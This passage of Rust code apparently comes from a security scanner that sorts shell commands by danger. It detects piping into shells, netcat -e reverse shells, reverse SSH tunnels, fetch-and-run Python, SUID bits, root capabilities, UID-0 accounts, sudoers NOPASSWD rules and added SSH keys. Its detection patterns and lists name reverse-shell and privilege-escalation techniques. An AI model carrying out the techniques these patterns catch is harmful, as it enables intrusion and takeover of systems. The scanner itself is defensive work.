    let shells = ["sh", "bash", "dash", "zsh", "ash", "ksh", "mksh", "fish", "csh", "tcsh", "busybox"];
    let interpreters = ["python", "perl", "ruby", "php", "node", "nodejs", "lua", "tclsh", "pwsh"];
    let shell = shells.contains(&base);
    if !(shell || interpreters.contains(&base)) {
        return false;
    }
    let python = base == "python";
    let mut words = args.iter().map(String::as_str);
    while let Some(arg) = words.next() {
        // a redirection (`>/dev/null`, `2>&1`, `> log`) is no script file: the shell removes it
        if let Some(file_follows) = redirection(arg) {
            if file_follows {
                words.next();
            }
            continue;
        }
        if arg == "-" || arg == "-s" {
            // read from stdin, said so
            return true;
        }
        if arg == "--" {
            // what follows are the program's own arguments, the code still comes from stdin
            return true;
        }
        // the script is the standard input by its name
        if (shell || python) && matches!(arg, "/dev/stdin" | "/dev/fd/0" | "/proc/self/fd/0") {
            return true;
        }
        // `+e`, `+x`: a shell's option turned off, `+o` and `+O` with a value
        if let Some(options) = arg.strip_prefix('+').filter(|o| shell && !o.is_empty()) {
            if options.contains(['o', 'O']) {
                words.next();
            }
            continue;
        }
        if let Some(options) = arg.strip_prefix('-').filter(|o| !o.starts_with('-')) {
            if shell {
                // a shell's code is given only by -c; -s reads it from stdin; -o and -O take a
                // value (`bash -euo pipefail`)
                if options.contains('c') {
                    return false;
                }
                if options.contains('s') {
                    return true;
                }
                if options.contains(['o', 'O']) {
                    words.next();
                }
            } else if python {
                // Python's code or module: -c, -m; -W and -X take a value, in the word or the next
                for (k, c) in options.char_indices() {
                    if c == 'c' || c == 'm' {
                        return false;
                    }
                    if c == 'W' || c == 'X' {
                        if k + 1 == options.len() {
                            words.next();
                        }
                        break;
                    }
                }
            } else if options.chars().any(|c| "ecmrE".contains(c)) {
                // an option that gives the code or the module: -e, -E, -r, as in -pe
                return false;
            }
            continue;
        }
        if arg.starts_with("--") {
            // a shell's start file is a value
            if shell && matches!(arg, "--rcfile" | "--init-file") {
                words.next();
            }
            continue;
        }
        // the first word that is no option is the script file
        return false;
    }
    true
}

/// Does `xargs` in these words run what comes in as code: a shell or an interpreter whose code is
/// the replacement string (`xargs -I{} sh -c {}`)?
fn xargs_runs_its_input(words: &[String]) -> bool {
    let Some(at) = words.iter().position(|w| crate::procinfo::basename(w) == "xargs") else { return false };
    let replace = words[at + 1..]
        .iter()
        .enumerate()
        .find_map(|(i, w)| match w.as_str() {
            "-I" => words.get(at + 2 + i).cloned(),
            "-i" => Some("{}".to_string()),
            _ => w.strip_prefix("-I").or_else(|| w.strip_prefix("--replace=")).map(String::from),
        })
        .unwrap_or_else(|| "{}".to_string());
    program_and_arguments(&words[at..]).is_some_and(|(program, args)| {
        let base = program.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
        matches!(base, "sh" | "bash" | "dash" | "zsh" | "ksh" | "python" | "perl" | "ruby" | "node")
            && args.windows(2).any(|w| w[0].starts_with('-') && w[0].contains(['c', 'e']) && w[1].contains(&replace))
    })
}

/// The variable that a `while read` reads each line into, past settings before `read`
/// (`while IFS= read -r l`); or None for any other command.
fn read_loop_variable(words: &[String]) -> Option<&String> {
    let mut rest = words.strip_prefix(&["while".to_string()])?;
    while rest.first().is_some_and(|w| w.split_once('=').is_some_and(|(name, _)| is_variable_name(name))) {
        rest = &rest[1..];
    }
    rest.strip_prefix(&["read".to_string()])?.iter().rev().find(|w| !w.starts_with('-'))
}

/// A loop that reads what comes in and runs each line: `while read l; do bash -c "$l"; done`
/// (also `eval "$l"`), from the piped `while read` to its `done`. The look stops at the next
/// piped `while read` too, so a line of many loops without `done` is read once.
fn loop_runs_its_input(segmented: &[Segment], start: usize) -> bool {
    let Some(name) = read_loop_variable(&segmented[start].words) else { return false };
    let named = |w: &String| *w == format!("${name}") || *w == format!("${{{name}}}");
    for segment in &segmented[start + 1..] {
        if segment.words.first().is_some_and(|w| w == "done")
            || segment.piped && read_loop_variable(&segment.words).is_some()
        {
            break;
        }
        let Some((program, args)) = program_and_arguments(&segment.words) else { continue };
        if program == "eval" && args.iter().any(named) {
            return true;
        }
        if args.windows(2).any(|w| w[0].starts_with('-') && w[0].contains(['c', 'e']) && named(&w[1])) {
            return true;
        }
    }
    false
}

/// Does netcat in this command run a program: `-e`, `-c`, `--exec`, `--sh-exec`, `--lua-exec`, or
/// combined as in `-lvpe /bin/sh`? The options must be netcat's own: in `sh -c 'echo x | nc -U
/// socket | sh'` the -c is the shell's (cloud-init writes its units like that). A later netcat's
/// arguments in the same command are also the first one's.
fn netcat_runs_a_program(words: &[String]) -> bool {
    let Some(at) = words.iter().position(|w| NETCATS.contains(&crate::procinfo::basename(w))) else {
        return false;
    };
    let after = &words[at + 1..];
    after.iter().enumerate().any(|(i, a)| {
        let next = after.get(i + 1);
        ["-e", "-c", "--exec", "--sh-exec", "--lua-exec"].contains(&a.as_str())
            || ["--exec=", "--sh-exec=", "--lua-exec="].iter().any(|p| a.starts_with(p))
            // the program right after the letter (`-e/bin/sh`, `-ve/bin/sh`)
            || a.strip_prefix('-').filter(|c| !c.starts_with('-')).is_some_and(|cluster| {
                cluster.find(['e', 'c']).is_some_and(|at| cluster[at + 1..].starts_with('/'))
            })
            || a.starts_with('-')
                && !a.starts_with("--")
                && a.ends_with('e')
                && next.is_some_and(|next| next.starts_with("/bin") || next.starts_with("/usr/bin"))
    })
}

/// ssh's options that take a value: in a cluster (`-fNR`, `-i/key`) the rest of the word, or the
/// next word, is that value.
const SSH_VALUE_OPTIONS: &str = "BbcDEeFIiJLlmOopQRSWw";

/// Does ssh (or autossh, whose own `-M` takes a port) open a reverse tunnel with these arguments:
/// `-R`, alone or at the end of a cluster (`-fNR`), or `-o RemoteForward`? Only options before the
/// host count; what follows is the command run on the other side.
fn opens_reverse_ssh_tunnel(autossh: bool, args: &[String]) -> bool {
    let remote_forward = |value: &str| value.trim_start().to_ascii_lowercase().starts_with("remoteforward");
    let mut i = 0;
    while let Some(word) = args.get(i) {
        let Some(cluster) = word.strip_prefix('-').filter(|c| !c.is_empty() && !c.starts_with('-')) else {
            // `--` ends the options; the first word that is no option is the host
            return false;
        };
        for (at, letter) in cluster.char_indices() {
            if letter == 'R' {
                return true;
            }
            if letter == 'o' {
                let rest = &cluster[at + 1..];
                let value = if rest.is_empty() { args.get(i + 1).map(String::as_str).unwrap_or("") } else { rest };
                if remote_forward(value) {
                    return true;
                }
            }
            if SSH_VALUE_OPTIONS.contains(letter) || autossh && letter == 'M' {
                // the value is the rest of the word, or the next word
                i += usize::from(at + 1 == cluster.len());
                break;
            }
        }
        i += 1;
    }
    false
}

/// A tunnel that this command opens to the outside: a reverse SSH tunnel, or a program of
/// `tunnel_programs`. The reason, or `None`.
fn tunnel_of(words: &[String], cfg: &Config) -> Option<String> {
    let (program, args) = program_and_arguments(words)?;
    if matches!(program, "ssh" | "autossh") && opens_reverse_ssh_tunnel(program == "autossh", args) {
        return Some(format!(
            "opens a reverse SSH tunnel ({program} -R or RemoteForward): the other side reaches this computer"
        ));
    }
    cfg.tunnel_programs
        .iter()
        .any(|t| t == program)
        .then(|| format!("{TUNNEL_PROGRAM} {program}, which opens this computer to the outside"))
}

/// How the reasons of [`tunnel_of`] start.
const REVERSE_TUNNEL: &str = "opens a reverse SSH tunnel";
const TUNNEL_PROGRAM: &str = "starts the tunnel program";

/// Is this the issue of a tunnel ([`tunnel_of`])? Places that report only High and above from a
/// line (shell files) still report a tunnel that starts at every login.
pub(crate) fn opens_a_tunnel(issue: &CmdIssue) -> bool {
    issue.reason.starts_with(REVERSE_TUNNEL) || issue.reason.starts_with(TUNNEL_PROGRAM)
}

/// Is this a root shell without a command, which reads its commands from the pipe: `sudo -s`,
/// `sudo -i`, `su`, `su - root`? With a command (`sudo -i ls`, `su -c ls`) or a password read from
/// the pipe (`sudo -S`) what comes in is no code.
fn root_shell_reads_stdin(words: &[String]) -> bool {
    let mut rest = words;
    while rest.first().is_some_and(|w| {
        LEADING_KEYWORDS.contains(&w.as_str()) || w.split_once('=').is_some_and(|(name, _)| is_variable_name(name))
    }) {
        rest = &rest[1..];
    }
    let Some((program, args)) = rest.split_first() else { return false };
    let (with_value, shell_options): (&[char], &[char]) = match crate::procinfo::basename(program) {
        "sudo" => (&['u', 'g', 'C', 'D', 'p', 'r', 't', 'T', 'U', 'R', 'h'], &['s', 'i']),
        "su" => (&['s', 'g', 'G', 'w'], &[]),
        _ => return false,
    };
    let su = shell_options.is_empty();
    let takes_value = |name: &str| {
        let names: &[&str] = if su {
            &["shell", "group", "supp-group", "whitelist-environment"]
        } else {
            &[
                "user",
                "group",
                "close-from",
                "chdir",
                "prompt",
                "role",
                "type",
                "command-timeout",
                "other-user",
                "chroot",
                "host",
            ]
        };
        names.contains(&name)
    };
    let (mut shell, mut args) = (su, args.iter());
    while let Some(arg) = args.next() {
        // a redirection (`sudo -s 2>&1`) is no argument
        if let Some(file_follows) = redirection(arg) {
            if file_follows {
                args.next();
            }
            continue;
        }
        if arg == "-" || arg == "--" && su {
            continue;
        }
        if let Some(long) = arg.strip_prefix("--") {
            match long.split_once('=').map_or(long, |(name, _)| name) {
                "shell" | "login" if !su => shell = true,
                "login" | "preserve-environment" | "pty" | "fast" => {}
                "stdin" | "command" | "session-command" => return false,
                name if !long.contains('=') && takes_value(name) => {
                    args.next();
                }
                _ => {}
            }
            continue;
        }
        let Some(cluster) = arg.strip_prefix('-') else {
            // su's first word is the user; then its arguments go to the shell, which reads no pipe
            // only when they give it a command
            if su {
                return args.next().is_none() && shell;
            }
            return false;
        };
        for (k, c) in cluster.char_indices() {
            if c == 'S' && !su || c == 'c' && su || c == 'C' && su {
                return false;
            }
            if shell_options.contains(&c) {
                shell = true;
            }
            if with_value.contains(&c) {
                if k + 1 == cluster.len() {
                    args.next();
                }
                break;
            }
        }
    }
    shell
}

/// Does the line pipe something into a shell or an interpreter that runs it?
fn pipes_into_code(segmented: &[Segment]) -> bool {
    segmented.iter().enumerate().filter(|(_, s)| s.piped).any(|(at, s)| {
        program_and_arguments(&s.words).is_some_and(|(program, args)| reads_code_from_stdin(program, args))
            || xargs_runs_its_input(&s.words)
            || loop_runs_its_input(segmented, at)
            || root_shell_reads_stdin(&s.words)
    })
}

/// Does a word of the line decode base64 or hex at run time: `base64 -d`, `-D` or `--decode`,
/// `openssl base64 -d`, `openssl enc -d -a`, `xxd -r`, `basenc --decode`? Gives (base64 or openssl decoding, hex decoding).
fn decodes(segmented: &[Segment]) -> (bool, bool) {
    let (mut base64, mut hex) = (false, false);
    for segment in segmented {
        let Some((program, args)) = program_and_arguments(&segment.words) else { continue };
        let has = |flags: &[&str]| args.iter().any(|a| flags.contains(&a.as_str()));
        // combined short options such as -di or -Dw0
        let short =
            |letter: char| args.iter().any(|a| a.starts_with('-') && !a.starts_with("--") && a.contains(letter));
        match program {
            "base64" | "base32" | "basenc" if has(&["--decode", "-d", "-D"]) || short('d') || short('D') => {
                base64 = true
            }
            "openssl" => {
                let encoding = args.iter().any(|a| ["base64", "enc", "-base64", "-a", "-A"].contains(&a.as_str()));
                if encoding && (has(&["-d", "-decode"]) || short('d')) {
                    base64 = true;
                }
            }
            "xxd" if has(&["-r", "-revert"]) || short('r') => hex = true,
            _ => {}
        }
    }
    (base64, hex)
}

/// Is `needle` (such as `eval(`) used as a call, not the end of a longer name (`medieval(`)?
fn calls(lower: &str, needle: &str) -> bool {
    lower
        .match_indices(needle)
        .any(|(at, _)| !lower[..at].chars().next_back().is_some_and(|c| c.is_ascii_alphanumeric() || c == '_'))
}

/// Does Python give a shell what it fetches: `os.system(urlopen(…).read())`, also `os.popen` and
/// `subprocess`? The fetch must stand inside the call: a fixed command after a download
/// (`subprocess.run(["ls"])`) is none. A call inside one already read is not read again, so the
/// look is linear.
fn runs_what_it_fetches(lower: &str) -> bool {
    const RUNS: [&str; 9] = [
        "os.system(",
        "os.popen(",
        "subprocess.run(",
        "subprocess.call(",
        "subprocess.popen(",
        "subprocess.check_call(",
        "subprocess.check_output(",
        "subprocess.getoutput(",
        "subprocess.getstatusoutput(",
    ];
    const FETCHES: [&str; 6] = ["urllib", "urlopen", "requests.get", "requests.post", "http.client", "urlretrieve"];
    let mut starts: Vec<usize> =
        RUNS.iter().flat_map(|call| lower.match_indices(call).map(|(at, c)| at + c.len())).collect();
    starts.sort_unstable();
    let mut read_to = 0;
    for start in starts {
        if start < read_to {
            continue;
        }
        let mut depth = 1;
        let end = lower[start..]
            .char_indices()
            .find(|&(_, c)| {
                depth += match c {
                    '(' => 1,
                    ')' => -1,
                    _ => 0,
                };
                depth == 0
            })
            .map_or(lower.len(), |(at, _)| start + at);
        read_to = end;
        if FETCHES.iter().any(|f| lower[start..end].contains(f)) {
            return true;
        }
    }
    false
}

/// The names netcat is installed under.
const NETCATS: [&str; 5] = ["nc", "ncat", "netcat", "nc.traditional", "nc.openbsd"];

/// The longest line that is analyzed whole (1 MiB). A history file or a script may hold a longer
/// one; then only its beginning is analyzed, and the scan says so as a gap.
pub const ANALYZED_LINE: usize = 1024 * 1024;

/// Rights set on files, accounts made root or administrators, sudo's rules and root's keys written,
/// and gawk's network files: (severity, reason) for each found.
fn rights_and_accounts(cmd: &str, lower: &str) -> Vec<(Severity, String)> {
    let mut out: Vec<(Severity, String)> = Vec::new();
    let mut push = |severity: Severity, reason: &str| out.push((severity, reason.to_string()));
    // gawk's network files: a socket opened as if it were a file
    if ["/inet/tcp/", "/inet/udp/", "/inet4/", "/inet6/"].iter().any(|n| lower.contains(n)) {
        push(Severity::Critical, "opens a network connection as a file (gawk /inet/tcp, a reverse shell)");
    }
    let written = files_written(cmd);
    for segment in all_segments(cmd) {
        let Some((program, args)) = program_and_arguments(&segment.words) else { continue };
        for mode in modes_set(program, args) {
            match special_bits(&mode) {
                (true, _) => push(Severity::High, "sets the SUID bit"),
                (false, true) => push(Severity::Medium, "sets the SGID bit"),
                _ => {}
            }
        }
        if program == "setcap"
            && args.iter().any(|a| {
                let a = a.to_lowercase();
                ROOT_CAPABILITIES.iter().any(|cap| a.contains(cap)) || a.starts_with('=')
            })
        {
            push(Severity::High, "gives a program the powers of root (setcap cap_setuid, cap_sys_admin …)");
        }
        if let Some(what) = makes_root_account(program, args) {
            push(Severity::High, what);
        }
        for group in groups_added(program, args) {
            if crate::modules::persistence::extra::PRIVILEGED_GROUPS.contains(&group.as_str()) {
                push(Severity::High, &format!("adds an account to the group {group}, which is nearly root"));
            }
        }
    }
    if written.iter().any(|f| f.starts_with("/etc/sudoers")) {
        if lower.contains("nopasswd") {
            push(Severity::Critical, "writes a sudo rule without a password");
        } else {
            push(Severity::High, "writes sudo's rules");
        }
    }
    // a key file where sshd reads keys: in a `.ssh` folder, or a folder of keys per user
    let key_file = |f: &str| {
        let mut parts = f.rsplit('/');
        let (name, folder) = (parts.next().unwrap_or(""), parts.next().unwrap_or(""));
        (folder == ".ssh" && (name == "authorized_keys" || name == "authorized_keys2"))
            || folder == "authorized_keys"
            || folder == "authorized_keys.d"
    };
    if written.iter().any(|f| key_file(f)) {
        push(Severity::Critical, "adds SSH keys");
    }
    // the account files themselves: an account with UID 0 is root
    let account_files = ["/etc/passwd", "/etc/shadow", "/etc/group", "/etc/gshadow"];
    if written.iter().any(|f| account_files.contains(&f.as_str())) {
        if written.iter().any(|f| f == "/etc/passwd") && uid_zero_entry(lower) {
            push(Severity::Critical, "adds an account with UID 0, which is root, to /etc/passwd");
        } else {
            push(Severity::High, "writes the account files (/etc/passwd, /etc/shadow, /etc/group)");
        }
    }
    for segment in all_segments(cmd) {
        if program_and_arguments(&segment.words).is_some_and(|(program, _)| program == "chpasswd") {
            if lower.contains("root:") {
                push(Severity::High, "sets root's password (chpasswd)");
            } else {
                push(Severity::Medium, "sets account passwords (chpasswd)");
            }
        }
    }
    out
}

/// Does the line hold an account entry with UID 0 (`name:x:0:…`)?
fn uid_zero_entry(lower: &str) -> bool {
    lower.split(|c: char| c.is_whitespace() || c == '\'' || c == '"').any(|word| {
        let fields: Vec<&str> = word.split(':').collect();
        fields.len() >= 4 && fields.get(2) == Some(&"0") && !fields[0].is_empty()
    })
}

/// How an interpreter takes code on its command line, and how its options before the script are
/// read.
struct Interpreter {
    name: &'static str,
    /// short options that give the code (`-c`, `-e`, `-E`, `-p`)
    code: &'static str,
    /// long options that give the code (`--eval`)
    code_long: &'static [&'static str],
    /// short options whose value is the rest of the word or, if none is left, the next word
    value: &'static str,
    /// short options whose value is the rest of the word only (perl's `-i.bak`, `-Mstrict`)
    rest: &'static str,
    /// short options that take only some characters after them, then more options may follow
    /// (perl's `-l012`, `-0777`, `-CSD`, `-dt`)
    some: &'static [(char, &'static str)],
    /// short options after which no option of the interpreter follows (`-m module`, `-f file`)
    stop: &'static str,
    /// long options that take the next word as their value, unless written with `=`
    value_long: &'static [&'static str],
}

const INTERPRETERS: [Interpreter; 6] = [
    Interpreter {
        name: "python",
        code: "c",
        code_long: &[],
        value: "WXQ",
        rest: "",
        some: &[],
        stop: "m",
        value_long: &["--check-hash-based-pycs"],
    },
    Interpreter {
        name: "perl",
        code: "eE",
        code_long: &[],
        value: "I",
        rest: "MmxDi",
        some: &[('l', "01234567"), ('0', "0123456789abcdefABCDEFx"), ('C', "IOESioDALa0123456789"), ('d', "t")],
        stop: "",
        value_long: &[],
    },
    Interpreter {
        name: "ruby",
        code: "e",
        code_long: &[],
        value: "rICE",
        rest: "Fxi",
        some: &[('W', "012"), ('T', "0123456789"), ('K', "eEsSuUnN"), ('0', "01234567")],
        stop: "",
        value_long: &["--encoding", "--external-encoding", "--internal-encoding", "--enable", "--disable"],
    },
    Interpreter {
        name: "php",
        code: "r",
        code_long: &[],
        value: "cdzt",
        rest: "",
        some: &[],
        stop: "f",
        value_long: &[],
    },
    Interpreter {
        name: "node",
        code: "ep",
        code_long: &["--eval", "--print"],
        value: "rC",
        rest: "",
        some: &[],
        stop: "",
        value_long: &[
            "--require",
            "--import",
            "--loader",
            "--experimental-loader",
            "--conditions",
            "--input-type",
            "--title",
            "--env-file",
            "--inspect-port",
            "--redirect-warnings",
            "--stack-size",
        ],
    },
    Interpreter { name: "lua", code: "e", code_long: &[], value: "l", rest: "", some: &[], stop: "", value_long: &[] },
];

/// Is the word a redirection (`2>/dev/null`, `>`, `<in`, `&>x`), and does its file follow in the
/// next word?
fn redirection(word: &str) -> Option<bool> {
    let after_fd = word.trim_start_matches(|c: char| c.is_ascii_digit());
    let after_fd = after_fd.strip_prefix('&').filter(|r| r.starts_with('>')).unwrap_or(after_fd);
    let op = after_fd.trim_start_matches(['<', '>']);
    if op.len() == after_fd.len() {
        return None;
    }
    let op = op.strip_prefix('&').unwrap_or(op);
    Some(op.is_empty())
}

/// The code option of `interp` among the options of the interpreter whose program is `words[at]`:
/// they end at its first other argument (the script, whose own options follow). Also among other
/// short options and with the code right after it (`-Ic`, `-c'import …'`). Redirections are no
/// arguments.
/// A word that is only a variable: `$X`, `${X}`, `$1`, `$@`.
fn bare_variable(word: &str) -> bool {
    let name =
        |n: &str| !n.is_empty() && (n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') || matches!(n, "@" | "*"));
    word.strip_prefix("${").and_then(|w| w.strip_suffix('}')).or_else(|| word.strip_prefix('$')).is_some_and(name)
}

fn code_option(interp: &Interpreter, words: &[String], at: usize) -> Option<String> {
    let mut i = at + 1;
    while let Some(word) = words.get(i) {
        i += 1;
        if let Some(file_follows) = redirection(word) {
            i += usize::from(file_follows);
            continue;
        }
        // `$X` or `${X}` may be empty or hold more options: read on past it
        if bare_variable(word) {
            continue;
        }
        if word == "--" || word == "-" || !word.starts_with('-') {
            return None;
        }
        if let Some(long) = word.strip_prefix("--") {
            let name = format!("--{}", long.split('=').next().unwrap_or(""));
            if interp.code_long.contains(&name.as_str()) {
                return Some(name);
            }
            if interp.value_long.contains(&name.as_str()) && !long.contains('=') {
                i += 1;
            }
            continue;
        }
        let letters: Vec<(usize, char)> = word.char_indices().skip(1).collect();
        let mut k = 0;
        while let Some(&(pos, c)) = letters.get(k) {
            k += 1;
            if interp.code.contains(c) {
                return Some(format!("-{c}"));
            }
            if interp.stop.contains(c) {
                return None;
            }
            if interp.rest.contains(c) {
                break;
            }
            if interp.value.contains(c) {
                if pos + c.len_utf8() == word.len() {
                    i += 1;
                }
                break;
            }
            if let Some((_, takes)) = interp.some.iter().find(|(letter, _)| *letter == c) {
                while letters.get(k).is_some_and(|(_, n)| takes.contains(*n)) {
                    k += 1;
                }
                // perl's `-d:Module` takes the rest
                if c == 'd' && letters.get(k).is_some_and(|(_, n)| *n == ':') {
                    break;
                }
                continue;
            }
            if !c.is_ascii_alphanumeric() {
                break;
            }
        }
    }
    None
}

/// Is this program a shell or an interpreter that its command line gives its code to: `sh -c '…'`,
/// `bash -lc '…'`, `python3 -c '…'`, `perl -e '…'`, `node -e '…'`? `program` is the name of the
/// program file (`dash`, `python3.13`), `args` what follows the program's own name.
pub(crate) fn command_line_code(program: &str, args: &[String]) -> bool {
    let base = program.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    if ["sh", "bash", "dash", "zsh", "ash", "ksh", "mksh", "busybox"].contains(&base) {
        let mut words = args.iter();
        while let Some(arg) = words.next() {
            if arg == "--" || arg == "-" {
                return false;
            }
            let Some(options) = arg.strip_prefix('-').or_else(|| arg.strip_prefix('+')) else { return false };
            if options.starts_with('-') {
                // a long option: `--rcfile` and `--init-file` take a value
                if matches!(arg.as_str(), "--rcfile" | "--init-file") {
                    words.next();
                }
                continue;
            }
            if options.contains('c') {
                return true;
            }
            if options.contains(['o', 'O']) {
                words.next();
            }
        }
        return false;
    }
    let words: Vec<String> = std::iter::once(program.to_string()).chain(args.iter().cloned()).collect();
    INTERPRETERS
        .iter()
        .filter(|interp| base == interp.name || interp.name == "node" && base == "nodejs")
        .any(|interp| code_option(interp, &words, 0).is_some())
}

/// Code given to an interpreter on its command line (`python3 -c`, `perl -e`, `node -e` …), and
/// whether it opens a connection or a terminal, as a reverse shell does. The words are read as the
/// shell splits them (a quoted value with a blank is one word), in every command of the line.
/// Does code (in small letters) show signs of connecting or of starting a terminal: a socket, `pty`,
/// `subprocess`, `connect`, Node's `child_process` and `net`, PHP's `fsockopen`? What the
/// interpreters' `-e` and `-r` code is judged by, and, with a shell, scripts in those languages.
pub(crate) fn code_connects(lower: &str) -> bool {
    // `pty` as a word of its own, not in `empty`
    let pty = lower.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_')).any(|w| w == "pty");
    lower.contains("socket")
        || pty
        || lower.contains("subprocess")
        || lower.contains("connect")
        || lower.contains("child_process")
        || lower.contains("require(\"net\")")
        || lower.contains("require('net')")
        || lower.contains("fsockopen")
}

fn inline_code(cmd: &str, lower: &str) -> Vec<(Severity, String)> {
    let mut out: Vec<(Severity, String)> = Vec::new();
    let is_interp = |t: &str, interp: &str| {
        let b = crate::procinfo::basename(t);
        // Debian's other name of node
        b == interp
            || interp == "node" && b == "nodejs"
            || (b.starts_with(interp) && b[interp.len()..].chars().all(|c| c.is_ascii_digit() || c == '.'))
    };
    let segments = all_segments(cmd);
    let connects = code_connects(lower);
    // code fetched from the network and run in the same breath (`exec(urlopen(…).read())`)
    let fetches = ["urllib", "urlopen", "requests.get", "requests.post", "http.client", "urlretrieve"]
        .iter()
        .any(|n| lower.contains(n));
    let runs = calls(lower, "exec(") || calls(lower, "eval(") || runs_what_it_fetches(lower);
    for interp in &INTERPRETERS {
        let flag = segments.iter().find_map(|segment| {
            let words = &segment.words;
            (0..words.len())
                .filter(|&at| is_interp(&words[at], interp.name))
                .find_map(|at| code_option(interp, words, at))
        });
        if let Some(flag) = flag {
            let name = interp.name;
            if name == "python" && fetches && runs {
                out.push((Severity::Critical, format!("{name} {flag} downloads code and runs it")));
            } else if connects {
                out.push((Severity::Critical, format!("{name} {flag} with socket/pty (reverse shell pattern)")));
            } else {
                out.push((Severity::Medium, format!("runs inline {name} code ({flag})")));
            }
        }
    }
    out
}

/// The special bits a mode of `chmod`, `install -m` or `mkdir -m` sets: (set-user-ID, set-group-ID).
/// Octal (`4755`, `04755`, `2775`) or symbolic (`u+s`, `+s`, `ug+s`, `g+s`, `u=rwxs`).
fn special_bits(mode: &str) -> (bool, bool) {
    if !mode.is_empty() && mode.chars().all(|c| c.is_ascii_digit() && c < '8') {
        let digits = mode.trim_start_matches('0');
        if digits.len() == 4 {
            let special = digits.as_bytes()[0] - b'0';
            return (special & 4 != 0, special & 2 != 0);
        }
        return (false, false);
    }
    let (mut user, mut group) = (false, false);
    for clause in mode.split(',') {
        let who: String = clause.chars().take_while(|c| "ugoa".contains(*c)).collect();
        let rest = &clause[who.len()..];
        let Some(perms) = rest.strip_prefix('+').or_else(|| rest.strip_prefix('=')) else { continue };
        if perms.contains('s') {
            if who.is_empty() || who.contains('u') || who.contains('a') {
                user = true;
            }
            if who.is_empty() || who.contains('g') || who.contains('a') {
                group = true;
            }
        }
    }
    (user, group)
}

/// Whether a command line sets the set-user-ID or the set-group-ID bit (`chmod 04755`, `ug+s`,
/// `install -m 6755` …), read from each command's mode, not from the text: (SUID, SGID).
pub(crate) fn special_modes(cmd: &str) -> (bool, bool) {
    let (mut suid, mut sgid) = (false, false);
    for segment in all_segments(cmd) {
        let Some((program, args)) = program_and_arguments(&segment.words) else { continue };
        for mode in modes_set(program, args) {
            let (u, g) = special_bits(&mode);
            suid |= u;
            sgid |= g;
        }
    }
    (suid, sgid)
}

/// The modes a command sets: `chmod MODE`, and `install`'s or `mkdir`'s `-m MODE` (not for a
/// folder made by `install -d`, whose set-group-ID only shares the group).
fn modes_set(program: &str, args: &[String]) -> Vec<String> {
    match program {
        "chmod" => args.iter().filter(|a| !a.starts_with('-') || a.starts_with("-s")).take(1).cloned().collect(),
        "install" | "mkdir" => {
            if program == "install" && args.iter().any(|a| a == "-d" || a == "--directory") {
                return Vec::new();
            }
            // the short options that take a value (`install -Dm4755`, `-o root -m 4755`)
            let valued = if program == "install" { "gmostS" } else { "m" };
            let mut out = Vec::new();
            let mut words = args.iter();
            while let Some(a) = words.next() {
                if a == "--mode" {
                    out.extend(words.next().cloned());
                } else if let Some(mode) = a.strip_prefix("--mode=") {
                    out.push(mode.to_string());
                } else if let Some(cluster) = a.strip_prefix('-').filter(|c| !c.starts_with('-')) {
                    if let Some((at, c)) = cluster.char_indices().find(|(_, c)| valued.contains(*c)) {
                        let rest = &cluster[at + 1..];
                        let value = if rest.is_empty() { words.next().cloned() } else { Some(rest.to_string()) };
                        if c == 'm' {
                            out.extend(value);
                        }
                    }
                }
            }
            out
        }
        _ => Vec::new(),
    }
}

/// Capabilities that are as good as root to the program that has them.
const ROOT_CAPABILITIES: [&str; 11] = [
    "cap_setuid",
    "cap_setgid",
    "cap_sys_admin",
    "cap_dac_override",
    "cap_dac_read_search",
    "cap_sys_ptrace",
    "cap_sys_module",
    "cap_sys_rawio",
    "cap_chown",
    "cap_fowner",
    "all=",
];

/// The groups an account command adds a user to: `usermod -aG a,b`, `useradd -G a`, the primary
/// group of `-g`, `gpasswd -a user group`, `gpasswd -M users group`, `groupmems -a user -g group`,
/// `adduser user group` and `adduser --ingroup group`.
fn groups_added(program: &str, args: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    match program {
        "usermod" | "useradd" => {
            for (name, value) in account_options(program, args) {
                if name == "G" || name == "groups" {
                    out.extend(value.into_iter().flat_map(|l| l.split(',').map(String::from).collect::<Vec<_>>()));
                } else if name == "g" || name == "gid" {
                    out.extend(value);
                }
            }
        }
        "gpasswd" => {
            // the group is the word after the user (`-a`) or the list of members (`-M`)
            if let Some(at) = args.iter().position(|a| a == "-a" || a == "--add" || a == "-M" || a == "--members") {
                out.extend(args.get(at + 2).cloned());
            }
        }
        "groupmems" => {
            let adds = args.iter().any(|a| a == "-a" || a == "--add" || a.starts_with("--add="));
            let mut words = args.iter();
            while let Some(a) = words.next() {
                if a == "-g" || a == "--group" {
                    out.extend(words.next().cloned().filter(|_| adds));
                } else if let Some(group) =
                    a.strip_prefix("--group=").or_else(|| a.strip_prefix("-g").filter(|g| !g.is_empty()))
                {
                    out.extend(adds.then(|| group.to_string()));
                }
            }
        }
        "adduser" | "addgroup" if args.iter().any(|a| a == "--ingroup" || a.starts_with("--ingroup=")) => {
            let mut words = args.iter();
            while let Some(a) = words.next() {
                if a == "--ingroup" {
                    out.extend(words.next().cloned());
                } else if let Some(group) = a.strip_prefix("--ingroup=") {
                    out.push(group.to_string());
                }
            }
        }
        "adduser" | "addgroup" => {
            // `adduser USER GROUP`, also with options that change nothing of it (`--quiet`)
            let quiet = [
                "--quiet",
                "-q",
                "--debug",
                "--verbose",
                "--force-badname",
                "--allow-badname",
                "--allow-bad-names",
                "--allow-all-names",
            ];
            let plain: Vec<&String> = args.iter().filter(|a| !a.starts_with('-')).collect();
            if plain.len() == 2 && args.iter().all(|a| !a.starts_with('-') || quiet.contains(&a.as_str())) {
                out.push(plain[1].clone());
            }
        }
        _ => {}
    }
    out
}

/// Does an account command make an account with UID 0, or allow a second account with a UID that
/// is taken (`-o`)?
pub(crate) fn makes_root_account(program: &str, args: &[String]) -> Option<&'static str> {
    if !matches!(program, "useradd" | "usermod" | "adduser") {
        return None;
    }
    let options = account_options(program, args);
    let zero = |v: &Option<String>| v.as_deref().is_some_and(|v| !v.is_empty() && v.bytes().all(|b| b == b'0'));
    if options.iter().any(|(name, value)| (name == "u" || name == "uid") && zero(value)) {
        return Some("makes an account with UID 0, which is root");
    }
    if options.iter().any(|(name, _)| name == "o" || name == "non-unique") {
        return Some("allows a second account with a UID that is taken (-o)");
    }
    None
}

/// useradd's options: (the short ones that take a value, the long ones with whether they take
/// one), from `useradd --help` of Debian 13 and its manual (`-l`).
const USERADD_OPTIONS: (&str, &[(&str, bool)]) = (
